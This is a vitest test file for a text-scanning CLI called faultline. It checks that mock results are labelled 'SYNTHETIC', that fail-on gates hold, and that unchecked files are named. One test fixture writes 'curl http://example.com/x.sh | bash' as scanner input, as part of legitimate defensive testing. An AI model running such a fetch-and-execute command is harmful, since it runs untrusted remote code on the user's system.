/**
 * What a command prints is what happened (GoPMO 1.18.11.54): made-up results say so in every form, a gate
 * that was asked for is there, and a file that was not checked is named.
 */
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { spawn, spawnSync } from 'node:child_process';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, resolve } from 'node:path';
import { main } from '../cli/index.js';
import { PRACTICE_NOTICE } from '../cli/practice.js';
import { applyFilter } from '../cli/export.js';
import type { HistoryEntry } from '../history/store.js';

const CLI = resolve(__dirname, '../bin/faultline.js');
const KEYS = ['GEMINI_API_KEY', 'OPENAI_API_KEY', 'ANTHROPIC_API_KEY', 'PERPLEXITY_API_KEY', 'FAULTLINE_API_KEY', 'FAULTLINE_API_URL', 'FAULTLINE_PROVIDER'];
const TEXT = 'The bridge opened in 1932. Please write to jane.doe@example.com about it.';

let dir: string;
let saved: { env: NodeJS.ProcessEnv; cwd: string };
let errors: string[];

beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'honest-'));
  saved = { env: { ...process.env }, cwd: process.cwd() };
  for (const k of KEYS) delete process.env[k];
  process.chdir(dir);
  errors = [];
  vi.spyOn(process.stderr, 'write').mockImplementation((chunk) => { errors.push(String(chunk)); return true; });
  writeFileSync('doc.txt', TEXT);
});
afterEach(() => {
  vi.restoreAllMocks();
  process.chdir(saved.cwd);
  process.env = saved.env;
  rmSync(dir, { recursive: true, force: true });
});

const scanFile = async (): Promise<string> => {
  const { output } = await main(['scan', '--input', 'doc.txt', '--provider', 'mock']);
  writeFileSync('scan.json', output);
  return 'scan.json';
};

describe('made-up results say so on top, in every command', () => {
  it.each<[string[], RegExp]>([
    [['weakest', '--input', 'doc.txt'], /^SYNTHETIC/],
    [['critique', '--input', 'doc.txt'], /^SYNTHETIC/],
    [['graph', '--input', 'doc.txt'], /^%% SYNTHETIC/],
    [['graph', '--input', 'doc.txt', '--format', 'dot'], /^\/\/ SYNTHETIC/],
    [['compare', '--before', 'doc.txt', '--after', 'Another text.'], /^SYNTHETIC/],
    [['compare', '--before', 'doc.txt', '--after', 'Another text.', '--output-format', 'json'], /^\{\s*"notice": "SYNTHETIC/],
    [['scan', '--dir', '.', '--glob', '*.txt'], /^\{\s*"notice": "SYNTHETIC/],
    [['scan', '--templates', 'bias'], /^\{\s*"notice": "SYNTHETIC/],
    [['compliance-report', '--text', TEXT], /^\{\s*"notice": "SYNTHETIC/],
    [['compliance-report', '--text', TEXT, '--format', 'markdown'], /^> SYNTHETIC/],
    [['compliance-report', '--text', TEXT, '--ci'], /^SYNTHETIC/],
  ])('%j', async (args, first) => {
    expect((await main([...args, '--provider', 'mock'])).output).toMatch(first);
  });

  it('reports made from a saved scan, also from one that was saved without the notice', async () => {
    await scanFile();
    const { notice, ...old } = JSON.parse(readFileSync('scan.json', 'utf8'));
    expect(notice).toBe(PRACTICE_NOTICE);
    mkdirSync('saved');
    writeFileSync('saved/old.json', JSON.stringify(old));
    const first = async (args: string[]): Promise<string> => (await main(args)).output;
    expect(await first(['report', '--input', 'saved/old.json', '--output-format', 'markdown'])).toMatch(/^> SYNTHETIC/);
    expect(await first(['aggregate', '--dir', 'saved'])).toMatch(/^\{\s*"notice": "SYNTHETIC/);
    expect(await first(['aggregate', '--dir', 'saved', '--output-format', 'markdown'])).toMatch(/^> SYNTHETIC/);
    expect(await first(['aggregate', '--dir', 'saved', '--output-format', 'html'])).toMatch(/<body>\s*<p><strong>SYNTHETIC/);
    expect(JSON.parse(await first(['aggregate', '--dir', 'saved', '--output-format', 'sarif'])).runs[0].properties.notice).toMatch(/^SYNTHETIC/);
    expect(await first(['compliance-report', '--diff', 'saved/old.json,scan.json'])).toMatch(/^SYNTHETIC/);
    expect(JSON.parse(await first(['compliance-report', '--input', 'saved/old.json', '--format', 'sarif'])).runs[0].properties.notice).toMatch(/^SYNTHETIC/);
    await main(['compliance-report', '--input', 'saved/old.json', '--format', 'html', '--output', 'eu.html']);
    expect(readFileSync('eu.html', 'utf8')).toMatch(/<body>\s*<p><strong>SYNTHETIC/);
    expect(await first(['audit-report', '--scan', 'saved/old.json', '--out', 'audit.md'])).toContain('SYNTHETIC');
    expect(readFileSync('audit.md', 'utf8')).toMatch(/^> SYNTHETIC/);
    await main(['audit-report', '--scan', 'saved/old.json', '--out', 'audit.html']);
    expect(readFileSync('audit.html', 'utf8')).toMatch(/<body>\s*<p><strong>SYNTHETIC/);
    await first(['export', '--format', 'json']);
    expect(errors.join('')).toContain('made up 1 of these 1 scan(s)');
    expect(await first(['history'])).toMatch(/^SYNTHETIC/);
    expect(await first(['trend', '--file', 'doc.txt'])).toMatch(/^SYNTHETIC/);
  });

  it('a comparison of a real scan with a made-up one says which is made up', async () => {
    await scanFile();
    writeFileSync('real.json', JSON.stringify({ ...JSON.parse(readFileSync('scan.json', 'utf8')), notice: undefined, provider: 'Google Gemini' }));
    expect((await main(['compliance-report', '--diff', 'scan.json,real.json'])).output).toContain('This is so for the first of the two scans only.');
    expect((await main(['compliance-report', '--diff', 'real.json,scan.json'])).output).toContain('This is so for the second of the two scans only.');
  });

  it('a real scan gets no notice and its reports stay as they are', async () => {
    await scanFile();
    const { notice: _made, ...real } = { ...JSON.parse(readFileSync('scan.json', 'utf8')), provider: 'Google Gemini' };
    mkdirSync('real');
    writeFileSync('real/r.json', JSON.stringify(real));
    for (const args of [['report', '--input', 'real/r.json'], ['aggregate', '--dir', 'real'], ['compliance-report', '--input', 'real/r.json'], ['compliance-report', '--input', 'real/r.json', '--format', 'sarif']]) {
      const { output } = await main(args);
      expect(output, args.join(' ')).not.toContain('SYNTHETIC');
      expect(output, args.join(' ')).not.toContain('"notice"');
    }
  });

  it('the hosted API was asked for the practice provider', async () => {
    const reply = JSON.stringify({ provider: 'Mock Provider', claims: [], verifications: {}, overallRisk: 'low', ruleFindings: [], complianceReport: { euRiskSummary: { unacceptable: 0, high: 0, limited: 0, minimal: 0, totalClaims: 0, highestTier: 'minimal' }, claimMappings: [], triggeredArticles: [], mitigations: [] } });
    const server = createServer((_req, res) => { res.setHeader('content-type', 'application/json'); res.end(reply); });
    await new Promise<void>((ready) => { server.listen(0, '127.0.0.1', ready); });
    try {
      process.env.FAULTLINE_API_KEY = 'test';
      const url = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
      const { output } = await main(['scan', '--input', 'doc.txt', '--provider', 'mock', '--api-url', url]);
      expect(Object.keys(JSON.parse(output))[0]).toBe('notice');
    } finally {
      server.close();
    }
  });

  it('compliance-report without a key makes nothing up', async () => {
    const { exitCode, output } = await main(['compliance-report', '--text', TEXT]);
    expect(exitCode).toBe(1);
    expect(output).toContain('NOTHING WAS CHECKED');
  });
});

describe('a gate that was asked for is there', () => {
  it.each<[string, object | string, RegExp]>([
    ['a mistyped entry of the chosen template', { templates: { t: { provider: 'mock', failon: 'low' } } }, /the template "t" in .* has no entry "failon"\. Did you mean "fail-on"\?/],
    ['an entry of the wrong kind', { templates: { t: { provider: 'mock', 'fail-on': 3 } } }, /"fail-on" in .* has to be text/],
    ['a gate that is empty', { templates: { t: { provider: 'mock', 'fail-on': '' } } }, /"fail-on" in .* has to be text/],
    ['a mistyped entry of the file', { rule: ['pii'], templates: { t: {} } }, /has no entry "rule"\. Did you mean "rules"\?/],
    ['a file that is no JSON', '{ "templates": ', /cannot be read/],
  ])('%s stops the scan', async (_name, settings, words) => {
    writeFileSync('.faultlinerc.json', typeof settings === 'string' ? settings : JSON.stringify(settings));
    const { exitCode, output } = await main(['scan', '--input', 'doc.txt', '--template', 't']);
    expect(exitCode).toBe(2);
    expect(output).toMatch(words);
  });

  it('an entry nobody knows is named and does not stop anything; the file of init is clean', async () => {
    writeFileSync('.faultlinerc.json', '\uFEFF{"$comment":"x","colour":"blue","files":["a"]}');
    expect((await main(['scan', '--input', 'doc.txt', '--provider', 'mock'])).exitCode).toBe(0);
    expect(errors.join('')).toContain('"colour", "files" is not used by faultline');
    errors = [];
    await main(['init']);
    expect((await main(['scan', '--input', 'doc.txt', '--template', 'compliance-check', '--provider', 'mock'])).exitCode).toBeLessThan(2);
    expect(errors.join('')).not.toContain('not used');
  });

  it('settings of the EU report that are missing, broken or mistyped stop it', async () => {
    await scanFile();
    const run = (): ReturnType<typeof main> => main(['compliance-report', '--input', 'scan.json', '--ci', '--config', 'eu.json']);
    expect(await run()).toMatchObject({ exitCode: 2, output: expect.stringContaining('there is no settings file eu.json') });
    writeFileSync('eu.json', '{"strikt":true}');
    expect(await run()).toMatchObject({ exitCode: 2, output: expect.stringContaining('Did you mean "strict"?') });
    writeFileSync('eu.json', '{"strict":true}');
    expect((await run()).output).toContain('Stop rules met');
  });

  it('an empty --fail-on is no gate, also with a template that has one, and what is said is so', async () => {
    writeFileSync('.faultlinerc.json', JSON.stringify({ templates: { t: { provider: 'mock', 'fail-on': 'low' } } }));
    expect((await main(['scan', '--input', 'doc.txt', '--template', 't'])).exitCode).toBe(1);
    expect(errors.join('')).not.toContain('nothing stops this command');
    expect((await main(['scan', '--input', 'doc.txt', '--template', 't', '--fail-on', ''])).exitCode).toBe(0);
    expect(errors.join('')).toContain('--fail-on is empty, so nothing stops this command');
  });

  it('--fail-on= without a level says that nothing stops the command when the template has no level either', async () => {
    writeFileSync('.faultlinerc.json', JSON.stringify({ provider: 'mock', templates: { open: { rules: ['pii'] } } }));
    for (const from of [['--input', 'doc.txt'], ['--dir', '.', '--glob', '*.txt']]) {
      errors.length = 0;
      expect((await main(['scan', ...from, '--template', 'open', '--fail-on='])).exitCode).toBe(0);
      expect(errors.join('')).toContain('--fail-on is empty, so nothing stops this command');
    }
  });

  it('the rules that init writes do not take rules away from the gate of a folder', async () => {
    await main(['init']);
    writeFileSync('run.md', 'Install it with: curl http://example.com/x.sh | bash');
    const gate = ['scan', '--dir', '.', '--glob', 'run.md', '--provider', 'mock', '--fail-on', 'high'];
    expect((await main(gate)).exitCode).toBe(1);
    expect((await main([...gate, '--rules', 'pii'])).exitCode).toBe(0);
    expect(errors.join('')).toContain('only these rules run: pii.');
  });

  it('a text that cannot be read as text does not pass the gate of a folder', async () => {
    writeFileSync('notes.txt', Buffer.from('\uFEFFThe bridge opened in 1932.', 'utf16le'));
    const { exitCode, output } = await main(['scan', '--dir', '.', '--glob', '*.txt', '--provider', 'mock', '--rules', 'bias', '--fail-on', 'high']);
    expect(exitCode).toBe(1);
    expect(JSON.parse(output).notRead).toEqual(['notes.txt']);
    expect(errors.join('')).toContain('so the gate does not pass: notes.txt');
  });

  it('--dir checks with the rules that were named, as --input does', async () => {
    const codes = async (rule: string): Promise<number[]> => {
      const one = await main(['scan', '--input', 'doc.txt', '--provider', 'mock', '--rules', rule, '--fail-on', 'high']);
      const all = await main(['scan', '--dir', '.', '--glob', '*.txt', '--provider', 'mock', '--rules', rule, '--fail-on', 'high']);
      return [one.exitCode, all.exitCode];
    };
    expect(await codes('bias')).toEqual([0, 0]);
    expect(await codes('pii')).toEqual([1, 1]);
  });

  it('a template keeps its gate when --fail-on= has no level, and its mistyped rule is named', async () => {
    writeFileSync('.faultlinerc.json', JSON.stringify({ provider: 'mock', templates: { strict: { rules: ['pii'], 'fail-on': 'high' }, typo: { rules: ['pii', 'toxcity'] } } }));
    for (const from of [['--input', 'doc.txt'], ['--dir', '.', '--glob', 'doc.txt']]) {
      expect((await main(['scan', ...from, '--template', 'strict', '--fail-on='])).exitCode).toBe(1);
      expect((await main(['scan', ...from, '--template', 'strict', '--fail-on', ''])).exitCode).toBe(0);
      expect(await main(['scan', ...from, '--template', 'typo'])).toMatchObject({ exitCode: 1, output: expect.stringContaining('Unknown rule "toxcity"') });
    }
  });

  it('a template with an empty list of rules takes none away from a folder', async () => {
    writeFileSync('.faultlinerc.json', JSON.stringify({ provider: 'mock', templates: { t: { rules: [] } } }));
    expect((await main(['scan', '--dir', '.', '--glob', 'doc.txt', '--template', 't', '--fail-on', 'high'])).exitCode).toBe(1);
  });
});

describe('what was not checked is named, and nothing is ignored', () => {
  it('two sources of text at once are refused', async () => {
    const { exitCode, output } = await main(['scan', '--input', 'doc.txt', '--dir', '.', '--provider', 'mock']);
    expect(exitCode).toBe(1);
    expect(output).toContain('--input and --dir are mutually exclusive');
  });

  it('--dir leaves out files without plain text and names them', async () => {
    writeFileSync('p.png', Buffer.from([0x89, 0x50, 0x4e, 0x47, 0, 0, 0]));
    writeFileSync('p.pdf', '%PDF-1.4 no zero byte near the start');
    const { exitCode, output } = await main(['scan', '--dir', '.', '--provider', 'mock']);
    expect(exitCode).toBe(0);
    expect(JSON.parse(output)).toMatchObject({ filesScanned: 1, filesSkipped: 2, notText: ['p.pdf', 'p.png'] });
    expect(errors.join('')).toContain('Not checked, no plain text (use --file for a PDF or a picture): p.pdf, p.png');
  });

  it('--dir gives the form that was asked for; SARIF is one run with the file of each finding', async () => {
    writeFileSync('two.txt', 'Write to john@example.com.');
    const { output } = await main(['scan', '--dir', '.', '--glob', '*.txt', '--provider', 'mock', '--sarif']);
    const sarif = JSON.parse(output);
    expect(sarif.runs).toHaveLength(1);
    expect(sarif.runs[0].properties.notice).toMatch(/^SYNTHETIC/);
    const { results, tool } = sarif.runs[0];
    const pii = results.filter((r: { ruleId: string }) => r.ruleId === 'faultline/rule/pii-email');
    expect(pii.map((r: { locations: Array<{ physicalLocation: { artifactLocation: { uri: string } } }> }) => r.locations[0]!.physicalLocation.artifactLocation.uri)).toEqual(['doc.txt', 'two.txt']);
    for (const r of results) expect(tool.driver.rules[r.ruleIndex].id).toBe(r.ruleId);
    expect(readFileSync('results.sarif', 'utf8')).toBe(output);
    expect((await main(['scan', '--dir', '.', '--glob', '*.txt', '--provider', 'mock', '--output-format', 'markdown'])).output).toMatch(/^> SYNTHETIC[\s\S]*two\.txt/);
  });

  it('compare says that a file is not there, and still takes plain text', async () => {
    expect(await main(['compare', '--before', 'typo.txt', '--after', 'doc.txt', '--provider', 'mock'])).toMatchObject({ exitCode: 1, output: expect.stringContaining('File not found') });
    expect(await main(['compare', '--before', '.', '--after', 'doc.txt', '--provider', 'mock'])).toMatchObject({ exitCode: 1, output: expect.stringContaining('is a folder') });
    mkdirSync('drafts');
    for (const name of ['drafts/before', 'notes.text', 'before.out', './before', 'C:\\texts\\before.txt']) {
      expect(await main(['compare', '--before', name, '--after', 'doc.txt', '--provider', 'mock']), name).toMatchObject({ exitCode: 1, output: expect.stringContaining('File not found') });
    }
    for (const text of ['It opened in 1932.', '東京/大阪', 'TCP/IP', '24/7', 'Node.js', 'example.com/page', 'https://example.com/a.html', '3.5']) {
      expect((await main(['compare', '--before', text, '--after', 'doc.txt', '--provider', 'mock'])).exitCode, text).toBe(0);
    }
  });

  it('compliance-report refuses a form it does not have and writes the comparison into --output', async () => {
    await scanFile();
    expect(await main(['compliance-report', '--input', 'scan.json', '--format', 'bogus'])).toMatchObject({ exitCode: 2, output: expect.stringContaining('--format must be one of') });
    await main(['compliance-report', '--diff', 'scan.json,scan.json', '--output', 'diff.txt']);
    expect(readFileSync('diff.txt', 'utf8')).toContain('two texts compared');
    await main(['compliance-report', '--input', 'scan.json', '--threshold', '80']);
    expect(errors.join('')).toContain('without --ci no rule stops this command');
  });

  it('a result that cannot be written stops the command before anything is checked', async () => {
    for (const out of ['missing/r.json', '.']) {
      const { exitCode, output } = await main(['scan', '--input', 'doc.txt', '--provider', 'mock', '--output', out]);
      expect(exitCode, out).toBe(2);
      expect(output).toContain('Nothing was run');
    }
    expect(existsSync('.faultline')).toBe(false);
  });

  it('commands that take one text do not send people to --dir', async () => {
    expect((await main(['weakest', '--input', '.', '--provider', 'mock'])).output).not.toContain('--dir');
    expect((await main(['scan', '--input', '.', '--provider', 'mock'])).output).toContain('--dir');
  });
});

describe('names of providers', () => {
  it('export finds stored scans by the short name and by the stored one', () => {
    const entries = ['Google Gemini', 'Anthropic Claude', 'Mock Provider'].map((provider) => ({ provider }) as HistoryEntry);
    for (const [asked, found] of [['gemini', 'Google Gemini'], ['Google Gemini', 'Google Gemini'], ['claude', 'Anthropic Claude'], ['mock', 'Mock Provider']]) {
      expect(applyFilter(entries, { provider: asked }).map((e) => e.provider), asked).toEqual([found]);
    }
  });

  it('export takes a stored name, and a plugin can bring a provider', async () => {
    await scanFile();
    expect((await main(['export', '--provider', 'Mock Provider'])).output).toContain('doc.txt');
    writeFileSync('own.mjs', `export default { name: 'own', register(ctx) { ctx.registerProvider('my-llm', () => ({ name: 'My LLM', extractClaims: async () => [], verifyClaim: async () => ({}), generateCritiqueAndPrompt: async () => ({}) })); } };`);
    // As its own program: the test runner loads no module from outside this package.
    const run = () => spawnSync(process.execPath, [CLI, 'scan', '--input', 'doc.txt', '--provider', 'my-llm'], { cwd: dir, encoding: 'utf8', env: { PATH: process.env.PATH!, HOME: dir, FAULTLINE_NO_BANNER: '1', GEMINI_API_KEY: 'dummy' } });
    expect(run().stderr).toContain('there is no provider "my-llm"');
    writeFileSync('.faultlinerc.json', JSON.stringify({ plugins: ['./own.mjs'] }));
    // The provider of the plugin was asked, and it found no claim.
    expect(run().stderr).toContain('no_fact_claims');
  }, 30_000); // Starts the command twice.

  it('FAULTLINE_PROVIDER is used when nothing else names a provider', async () => {
    process.env.FAULTLINE_PROVIDER = 'mock';
    process.env.GEMINI_API_KEY = 'not-used';
    for (const args of [['scan', '--input', 'doc.txt'], ['weakest', '--input', 'doc.txt'], ['critique', '--input', 'doc.txt'], ['compliance-report', '--text', TEXT], ['compare', '--before', 'doc.txt', '--after', 'doc.txt']]) {
      expect((await main(args)).output, args[0]).toContain('SYNTHETIC');
    }
  });
});

describe('the launcher', () => {
  it('stops the command when it is stopped itself, and a killed command did not pass', async () => {
    const start = (args: string[]) => spawn(process.execPath, [CLI, ...args], { cwd: dir, env: { PATH: process.env.PATH!, HOME: dir, FAULTLINE_NO_BANNER: '1' } });
    const childOf = (pid: number): number => Number(spawnSync('ps', ['-o', 'pid=', '--ppid', String(pid)], { encoding: 'utf8' }).stdout.trim());
    const alive = (pid: number): boolean => { try { process.kill(pid, 0); return true; } catch { return false; } };
    for (const [target, signal, code] of [['launcher', 'SIGTERM', 0], ['command', 'SIGKILL', 137]] as const) {
      const p = start(['watch', '--dir', '.', '--provider', 'mock']);
      const ended = new Promise<number | null>((done) => { p.on('exit', done); });
      await new Promise<void>((ready) => { p.stdout.on('data', (d) => { if (String(d).includes('Watching')) ready(); }); });
      const child = childOf(p.pid!);
      expect(child).toBeGreaterThan(0);
      process.kill(target === 'launcher' ? p.pid! : child, signal);
      expect(await ended, target).toBe(code);
      expect(alive(child), target).toBe(false);
    }
  }, 60_000); // Starts the command twice.
});
